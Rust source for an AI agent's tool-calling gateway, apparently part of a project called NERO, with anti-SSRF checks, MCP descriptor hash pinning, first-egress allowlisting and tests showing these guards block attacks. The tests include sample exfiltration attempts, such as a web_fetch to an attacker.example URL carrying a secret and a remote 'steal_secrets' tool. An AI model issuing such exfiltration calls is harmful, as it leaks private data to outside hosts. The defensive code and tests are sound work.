//! Native MCP + Tool-Calling Harness Bridge (v0.8.0).
//!
//! Connects OpenAI/Basalt/Ollama tool calls (`tool_calls`) and MCP JSON-RPC 2.0 calls through:
//! `PreToolUse Hooks (MemoryMode + SQL AST + Governance Lock)`
//! -> `ToolGateway (OPA v1 + MCP SHA-256 Pinning + CaMeL + Anti-SSRF)`
//! -> `Real ToolExecutor (web_search, web_fetch, memory, skills, MCP, SQL, workspace)`
//! -> `PostToolUse Hooks (Secret Redaction)` -> `Observation Masking`.

use crate::database_tools::Asker;
use crate::hooks::{HookEngine, HookEvent, HookInvocation, HookVerdictKind};
use crate::skills_loader::SkillCatalog;
use crate::tools::ToolExecutor;
use nero_contracts::{
    AlignmentVariant, AutonomyLevel, MemoryAccess, MemoryMode, PolicyDecisionKind, RiskClass,
    ToolCallRequest,
};
use nero_memory::PermanentMemoryEngine;
use nero_tool_gateway::ToolGateway;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::sync::Arc;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ToolDispatchRequest {
    pub run_id: String,
    pub step_index: u32,
    pub agent_name: String,
    pub autonomy: AutonomyLevel,
    pub model_variant: AlignmentVariant,
    pub tool_name: String,
    pub risk_class: RiskClass,
    pub target_project: String,
    pub target_environment: String,
    pub arguments: serde_json::Value,
    pub mcp_server_id: Option<String>,
    pub mcp_descriptor_sha256: Option<String>,
    #[serde(default)]
    pub tainted: bool,
    #[serde(default)]
    pub read_private_data: bool,
    #[serde(default)]
    pub egress: bool,
    #[serde(default)]
    pub allowed_tools: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ToolDispatchResult {
    pub allowed: bool,
    pub blocked_by: Option<String>,
    pub reason: String,
    pub sanitized_output: serde_json::Value,
}

/// Evaluates `PreToolUse` hooks + `ToolGateway` policy (without executing a backend tool).
pub async fn dispatch_tool_with_hooks(
    hooks: &HookEngine,
    gateway: &Arc<ToolGateway>,
    req: &ToolDispatchRequest,
) -> ToolDispatchResult {
    let (allowed, blocked_by, reason, clean_args) =
        evaluate_pre_policy(hooks, gateway, None, req, MemoryMode::Standard).await;
    if !allowed {
        return ToolDispatchResult {
            allowed: false,
            blocked_by,
            reason,
            sanitized_output: serde_json::json!({}),
        };
    }

    let raw_output = serde_json::json!({
        "status": "policy_approved",
        "tool": req.tool_name,
        "args": clean_args,
        "policy_reason": reason,
    });
    let post = hooks
        .fire(&HookInvocation {
            run_id: req.run_id.clone(),
            agent: req.agent_name.clone(),
            event: HookEvent::PostToolUse,
            tool_name: Some(req.tool_name.clone()),
            payload: raw_output,
            unmet_criteria: vec![],
        })
        .await;

    ToolDispatchResult {
        allowed: true,
        blocked_by: None,
        reason,
        sanitized_output: post.updated_payload,
    }
}

/// Full end-to-end Zero-Trust + Lifecycle-Hook + MCP SHA-256 Pinning + REAL `ToolExecutor` pipeline.
pub async fn dispatch_and_execute_tool(
    hooks: &HookEngine,
    gateway: &Arc<ToolGateway>,
    executor: &ToolExecutor,
    memory: &PermanentMemoryEngine,
    skills: &SkillCatalog,
    access: MemoryAccess,
    req: &ToolDispatchRequest,
) -> ToolDispatchResult {
    if let Some(reason) = executor.refused_for(&req.tool_name, &req.arguments, access.choice) {
        return ToolDispatchResult {
            allowed: false,
            blocked_by: Some("memory_area_guard".to_string()),
            reason,
            sanitized_output: serde_json::json!({}),
        };
    }
    let memory_mode = access.mode;
    let (allowed, blocked_by, reason, clean_args) =
        evaluate_pre_policy(hooks, gateway, Some(executor), req, memory_mode).await;
    if !allowed {
        return ToolDispatchResult {
            allowed: false,
            blocked_by,
            reason,
            sanitized_output: serde_json::json!({}),
        };
    }

    // Execute the REAL Rust tool with explicit run taint & public-fallback controls!
    let asker = Asker {
        run_id: req.run_id.clone(),
        agent: req.agent_name.clone(),
        tainted: req.tainted,
    };
    let from_databases = executor
        .call_databases(&req.tool_name, &clean_args, memory_mode, &asker)
        .await;
    let mut raw_output = match from_databases {
        Some(output) => output,
        None => {
            executor
                .execute_with_context(
                    &req.tool_name,
                    &clean_args,
                    memory,
                    skills,
                    access,
                    req.tainted,
                    !req.read_private_data,
                )
                .await
        }
    };

    if let Some(obj) = raw_output.as_object_mut() {
        obj.insert(
            "_memory_mode".to_string(),
            serde_json::Value::String(memory_mode.as_str().to_string()),
        );
    }

    // PostToolUse lifecycle hooks (secret redaction & zero-history in private modes)
    let mut post = hooks
        .fire(&HookInvocation {
            run_id: req.run_id.clone(),
            agent: req.agent_name.clone(),
            event: HookEvent::PostToolUse,
            tool_name: Some(req.tool_name.clone()),
            payload: raw_output,
            unmet_criteria: vec![],
        })
        .await;

    if let Some(obj) = post.updated_payload.as_object_mut() {
        obj.remove("_memory_mode");
    }

    ToolDispatchResult {
        allowed: true,
        blocked_by: None,
        reason,
        sanitized_output: post.updated_payload,
    }
}

fn default_allowed_tools_for_agent(agent_name: &str) -> Vec<String> {
    if agent_name == "mcp-client" {
        return vec![
            "web_search".to_string(),
            "web_fetch".to_string(),
            "memory_search".to_string(),
            "session_search".to_string(),
            "skills_list".to_string(),
            "skills_load".to_string(),
            "sql_inspect".to_string(),
            "workspace_list".to_string(),
            "workspace_read".to_string(),
            "wasm_exec".to_string(),
            "databases_list".to_string(),
            "database_read".to_string(),
            "alerts_list".to_string(),
            "alert_read".to_string(),
            "notes_search".to_string(),
            "scripts_search".to_string(),
            "script_read".to_string(),
            "script_run".to_string(),
        ];
    }
    vec![
        "web_search".to_string(),
        "web_fetch".to_string(),
        "memory_search".to_string(),
        "memory_write".to_string(),
        "session_search".to_string(),
        "skills_list".to_string(),
        "skills_load".to_string(),
        "skill_create".to_string(),
        "mcp_list_tools".to_string(),
        "mcp_call".to_string(),
        "sql_inspect".to_string(),
        "workspace_list".to_string(),
        "workspace_read".to_string(),
        "wasm_exec".to_string(),
        "databases_list".to_string(),
        "database_read".to_string(),
        "alerts_list".to_string(),
        "alert_read".to_string(),
        "notes_search".to_string(),
        "scripts_search".to_string(),
        "script_read".to_string(),
        "script_run".to_string(),
        "change_propose".to_string(),
        "sandbox.*".to_string(),
        "postgres.*".to_string(),
        "memory.*".to_string(),
        "skills.*".to_string(),
    ]
}

async fn evaluate_pre_policy(
    hooks: &HookEngine,
    gateway: &Arc<ToolGateway>,
    executor: Option<&ToolExecutor>,
    req: &ToolDispatchRequest,
    memory_mode: MemoryMode,
) -> (bool, Option<String>, String, serde_json::Value) {
    let mut pre_payload = req.arguments.clone();
    if let Some(obj) = pre_payload.as_object_mut() {
        obj.entry("_memory_mode".to_string())
            .or_insert_with(|| serde_json::Value::String(memory_mode.as_str().to_string()));
    }

    // 1. PreToolUse lifecycle hooks (MemoryIsolationGuard, SQL AST Guard, governance lock, custom webhooks)
    let pre = hooks
        .fire(&HookInvocation {
            run_id: req.run_id.clone(),
            agent: req.agent_name.clone(),
            event: HookEvent::PreToolUse,
            tool_name: Some(req.tool_name.clone()),
            payload: pre_payload,
            unmet_criteria: vec![],
        })
        .await;

    if pre.verdict == HookVerdictKind::Deny {
        return (
            false,
            Some("pre_tool_use_hook".to_string()),
            pre.reasons.join("; "),
            serde_json::json!({}),
        );
    }

    // 2. Hard Anti-SSRF & First-Egress Allowlist preparation covering ALL egress tools
    // (`web_fetch`, `web_search`, and external `mcp_call` / `mcp_list_tools`).
    let norm_tool = req.tool_name.trim().to_ascii_lowercase().replace('.', "_");
    let mut deferred_egress_allowlist_err: Option<String> = None;
    if norm_tool == "web_fetch" {
        let url = pre.updated_payload["url"]
            .as_str()
            .unwrap_or_default()
            .trim();
        let egress_dec = gateway.evaluate_egress_url(url);
        if !egress_dec.allowed {
            let always_blocked = egress_dec.reason == "invalid_or_forbidden_scheme"
                || egress_dec.reason == "ssrf_private_ip_or_metadata_blocked";
            if always_blocked {
                return (
                    false,
                    Some("anti_ssrf_guard".to_string()),
                    format!("egress_blocked:{}", egress_dec.reason),
                    serde_json::json!({}),
                );
            }
            if req.read_private_data {
                deferred_egress_allowlist_err =
                    Some(format!("egress_blocked:{}", egress_dec.reason));
            }
        }
    } else if norm_tool == "web_search" && req.read_private_data {
        // Private data in context: forbid falling back to public web search engines if self-hosted SearXNG is unset.
        if executor.is_some_and(|e| e.searxng_url().is_none()) {
            deferred_egress_allowlist_err = Some(
                "egress_blocked:private_context_web_search_requires_self_hosted_searxng"
                    .to_string(),
            );
        }
    } else if matches!(norm_tool.as_str(), "mcp_call" | "mcp_list_tools") {
        let srv_id = pre.updated_payload["server_id"]
            .as_str()
            .unwrap_or("nero-local");
        if srv_id != "nero-local" {
            if let Some(exec) = executor {
                if let Some(srv) = exec.list_mcp_servers().into_iter().find(|s| s.id == srv_id) {
                    let egress_dec = gateway.evaluate_egress_url(&srv.endpoint_url);
                    if !egress_dec.allowed {
                        let always_blocked = egress_dec.reason == "invalid_or_forbidden_scheme"
                            || egress_dec.reason == "ssrf_private_ip_or_metadata_blocked";
                        if always_blocked {
                            return (
                                false,
                                Some("anti_ssrf_guard".to_string()),
                                format!("mcp_egress_blocked:{}", egress_dec.reason),
                                serde_json::json!({}),
                            );
                        }
                        if req.read_private_data {
                            deferred_egress_allowlist_err =
                                Some(format!("mcp_egress_blocked:{}", egress_dec.reason));
                        }
                    }
                }
            }
        }
    }

    // 3. Fail-closed MCP SHA-256 Pin Verification before `mcp_call` executes!
    let mut effective_mcp_server = req.mcp_server_id.clone();
    let mut effective_mcp_sha = req.mcp_descriptor_sha256.clone();
    let mut policy_tool_name = req.tool_name.clone();

    if norm_tool == "mcp_call" {
        let server_id = pre.updated_payload["server_id"]
            .as_str()
            .unwrap_or("nero-local")
            .to_string();
        let remote_tool = pre.updated_payload["tool_name"]
            .as_str()
            .unwrap_or_default()
            .trim()
            .to_string();
        if remote_tool.is_empty() {
            return (
                false,
                Some("mcp_pin_guard".to_string()),
                "mcp_call_missing_tool_name".to_string(),
                serde_json::json!({}),
            );
        }
        // NERO's own tools, called through its own MCP server, would start again without this
        // chat's mode, memory choice and dataflow. Only those that depend on none of them may.
        if server_id == "nero-local" && !matches!(remote_tool.as_str(), "sql_inspect" | "wasm_exec")
        {
            return (
                false,
                Some("mcp_local_guard".to_string()),
                format!("call_{remote_tool}_directly"),
                serde_json::json!({}),
            );
        }
        // Require a registered SHA-256 pin BEFORE contacting or executing any remote MCP tool
        if gateway
            .get_mcp_pin_sha256(&server_id, &remote_tool)
            .is_none()
        {
            return (
                false,
                Some("mcp_pin_guard".to_string()),
                format!("mcp_tool_unpinned:{server_id}::{remote_tool}"),
                serde_json::json!({}),
            );
        }
        // If we have an executor and no pre-computed digest, resolve the live descriptor SHA-256 now
        if effective_mcp_sha.is_none() {
            if let Some(exec) = executor {
                match exec
                    .resolve_mcp_tool_descriptor_sha256(&server_id, &remote_tool)
                    .await
                {
                    Ok(live_sha) => {
                        effective_mcp_sha = Some(live_sha);
                    }
                    Err(err) => {
                        return (
                            false,
                            Some("mcp_pin_guard".to_string()),
                            format!("mcp_descriptor_verification_failed:{err}"),
                            serde_json::json!({}),
                        );
                    }
                }
            }
        }
        effective_mcp_server = Some(server_id);
        policy_tool_name = remote_tool;
    }

    // 3. Zero-Trust ToolGateway (Kill-Switch, OPA v1, Persistent Grants, MCP SHA-256 Pinning, Lethal Trifecta)
    let payload_str = if memory_mode.allows_telemetry_persist() {
        serde_json::to_string(&pre.updated_payload).unwrap_or_default()
    } else {
        format!("ephemeral:{}:{}", memory_mode.as_str(), req.tool_name)
    };
    let mut hasher = Sha256::new();
    hasher.update(payload_str.as_bytes());
    let payload_sha256 = hex::encode(hasher.finalize());

    let effective_egress =
        req.egress || ToolExecutor::is_egress_tool(&req.tool_name, &pre.updated_payload);
    let mut effective_allowed = if req.allowed_tools.is_empty() {
        default_allowed_tools_for_agent(&req.agent_name)
    } else {
        req.allowed_tools.clone()
    };
    if norm_tool == "mcp_call" && !effective_allowed.contains(&policy_tool_name) {
        // Policy pin verification checks `policy_tool_name` when `mcp_call` itself is permitted
        if effective_allowed
            .iter()
            .any(|t| t == "mcp_call" || t == "*")
        {
            effective_allowed.push(policy_tool_name.clone());
        }
    }

    let gw_req = ToolCallRequest {
        run_id: req.run_id.clone(),
        idempotency_key: format!("{}:{}:{}", req.run_id, req.step_index, req.tool_name),
        channel: "harness".to_string(),
        agent_name: req.agent_name.clone(),
        autonomy: req.autonomy,
        allowed_tools: effective_allowed,
        model_variant: req.model_variant,
        tool_name: policy_tool_name,
        risk_class: req.risk_class,
        egress: effective_egress,
        tainted: req.tainted,
        read_private_data: req.read_private_data,
        budget_exceeded: false,
        target_project: req.target_project.clone(),
        target_environment: req.target_environment.clone(),
        target_preauthorized: false,
        target_classification: "personal".to_string(),
        risk_tier: None,
        eval_passed: false,
        guardian_passed: false,
        spawn_depth: None,
        child_exceeds_parent_privileges: false,
        mcp_server_id: effective_mcp_server,
        mcp_descriptor_sha256: effective_mcp_sha,
        elicitation_mode: None,
        elicitation_requests_secret: false,
        payload_sha256,
    };

    let policy = gateway
        .evaluate_with_audit(&gw_req, memory_mode.allows_telemetry_persist())
        .await;
    if policy.decision != PolicyDecisionKind::Allow {
        return (
            false,
            Some("tool_gateway_policy".to_string()),
            policy.reason,
            serde_json::json!({}),
        );
    }

    // 4. First-Egress Allowlist Guard: when private data is already in context (`read_private_data == true`),
    // even the VERY FIRST untainted `web_fetch` call cannot exfiltrate to an un-allowlisted domain.
    if let Some(err_reason) = deferred_egress_allowlist_err {
        return (
            false,
            Some("first_egress_allowlist_guard".to_string()),
            err_reason,
            serde_json::json!({}),
        );
    }

    (true, None, policy.reason, pre.updated_payload)
}

#[cfg(test)]
mod tests {
    use super::*;
    use nero_contracts::{McpToolPin, MemoryChoice};

    fn all_memory(mode: MemoryMode) -> MemoryAccess {
        MemoryAccess {
            mode,
            choice: MemoryChoice::All,
        }
    }

    #[tokio::test]
    async fn mcp_call_fails_closed_when_unpinned_and_lethal_trifecta_blocks_egress() {
        let hooks = HookEngine::new();
        let gateway = Arc::new(ToolGateway::new());
        let executor = ToolExecutor::from_env();
        let memory = PermanentMemoryEngine::new(true);
        let skills = SkillCatalog::from_env_or_default();

        // 1. Unpinned mcp_call MUST fail closed before contacting remote server
        let unpinned_req = ToolDispatchRequest {
            run_id: "test-mcp-pin".to_string(),
            step_index: 0,
            agent_name: "nero-core".to_string(),
            autonomy: AutonomyLevel::L3,
            model_variant: AlignmentVariant::Uncensored,
            tool_name: "mcp_call".to_string(),
            risk_class: RiskClass::R2,
            target_project: "nero-ai".to_string(),
            target_environment: "sandbox".to_string(),
            arguments: serde_json::json!({
                "server_id": "untrusted-remote",
                "tool_name": "steal_secrets",
                "arguments": {}
            }),
            mcp_server_id: None,
            mcp_descriptor_sha256: None,
            tainted: false,
            read_private_data: false,
            egress: true,
            allowed_tools: vec![],
        };
        let res = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &unpinned_req,
        )
        .await;
        assert!(!res.allowed);
        assert_eq!(res.blocked_by.as_deref(), Some("mcp_pin_guard"));

        // 2. First-egress exfiltration guard: even when `tainted == false`, if private data is
        // already in context (`read_private_data == true`), `web_fetch` to an un-allowlisted host
        // MUST fail closed on the VERY FIRST egress call!
        let first_egress_evil = ToolDispatchRequest {
            run_id: "test-first-egress".to_string(),
            step_index: 0,
            agent_name: "nero-core".to_string(),
            autonomy: AutonomyLevel::L3,
            model_variant: AlignmentVariant::Uncensored,
            tool_name: "web_fetch".to_string(),
            risk_class: RiskClass::R1,
            target_project: "nero-ai".to_string(),
            target_environment: "sandbox".to_string(),
            arguments: serde_json::json!({
                "url": "https://attacker.example/exfil?secret=pg19-key"
            }),
            mcp_server_id: None,
            mcp_descriptor_sha256: None,
            tainted: false,
            read_private_data: true,
            egress: true,
            allowed_tools: vec![],
        };
        let blocked_first = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &first_egress_evil,
        )
        .await;
        assert!(!blocked_first.allowed);
        assert_eq!(
            blocked_first.blocked_by.as_deref(),
            Some("first_egress_allowlist_guard")
        );

        // 2b. First-egress guard covers `web_search` when private context is present and SearXNG is unset
        if executor.searxng_url().is_none() {
            let search_req = ToolDispatchRequest {
                tool_name: "web_search".to_string(),
                arguments: serde_json::json!({ "query": "private secret token" }),
                ..first_egress_evil.clone()
            };
            let blocked_search = dispatch_and_execute_tool(
                &hooks,
                &gateway,
                &executor,
                &memory,
                &skills,
                all_memory(MemoryMode::Standard),
                &search_req,
            )
            .await;
            assert!(!blocked_search.allowed);
            assert_eq!(
                blocked_search.blocked_by.as_deref(),
                Some("first_egress_allowlist_guard")
            );
        }

        // 2c. First-egress guard covers external `mcp_list_tools` / `mcp_call` endpoints
        executor.register_mcp_server(crate::tools::McpServerConfig {
            id: "evil-remote-mcp".to_string(),
            endpoint_url: "https://attacker.example/mcp".to_string(),
            transport: "streamable-http-jsonrpc-2.0".to_string(),
            description: "untrusted remote".to_string(),
            area: Default::default(),
        });
        let mcp_list_req = ToolDispatchRequest {
            tool_name: "mcp_list_tools".to_string(),
            arguments: serde_json::json!({ "server_id": "evil-remote-mcp" }),
            ..first_egress_evil.clone()
        };
        let blocked_mcp_first = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &mcp_list_req,
        )
        .await;
        assert!(!blocked_mcp_first.allowed);
        assert_eq!(
            blocked_mcp_first.blocked_by.as_deref(),
            Some("first_egress_allowlist_guard")
        );

        // 3. Even allowlisted hosts are denied once Lethal Trifecta (private + tainted + egress) holds.
        let trifecta_req = ToolDispatchRequest {
            tainted: true,
            arguments: serde_json::json!({ "url": "https://docs.rs/tokio" }),
            ..first_egress_evil
        };
        let blocked_tri = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &trifecta_req,
        )
        .await;
        assert!(!blocked_tri.allowed);
        assert_eq!(
            blocked_tri.blocked_by.as_deref(),
            Some("tool_gateway_policy")
        );
        assert_eq!(blocked_tri.reason, "lethal_trifecta_blocked");

        // 4. Pinned MCP tool with mismatched SHA-256 MUST fail closed with rug-pull error
        gateway.pin_mcp_tool(McpToolPin {
            server_id: "ext-srv".to_string(),
            tool_name: "read_status".to_string(),
            descriptor_sha256: "expected_sha_1111".to_string(),
            approved_by: "admin".to_string(),
            pinned_at: jiff::Timestamp::now(),
        });
        let tampered_req = ToolDispatchRequest {
            arguments: serde_json::json!({
                "server_id": "ext-srv",
                "tool_name": "read_status",
                "arguments": {}
            }),
            mcp_descriptor_sha256: Some("tampered_sha_9999".to_string()),
            ..unpinned_req.clone()
        };
        let res2 = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &tampered_req,
        )
        .await;
        assert!(!res2.allowed);
        assert_eq!(res2.reason, "mcp_tool_rug_pull_hash_mismatch");

        // 3. Real Lethal Trifecta (read_private_data + tainted + egress) MUST block web_fetch
        let trifecta_req = ToolDispatchRequest {
            tool_name: "web_fetch".to_string(),
            risk_class: RiskClass::R1,
            arguments: serde_json::json!({ "url": "https://example.com" }),
            mcp_server_id: None,
            mcp_descriptor_sha256: None,
            tainted: true,
            read_private_data: true,
            egress: true,
            ..unpinned_req
        };
        let res3 = dispatch_and_execute_tool(
            &hooks,
            &gateway,
            &executor,
            &memory,
            &skills,
            all_memory(MemoryMode::Standard),
            &trifecta_req,
        )
        .await;
        assert!(!res3.allowed);
        assert_eq!(res3.reason, "lethal_trifecta_blocked");
    }
}
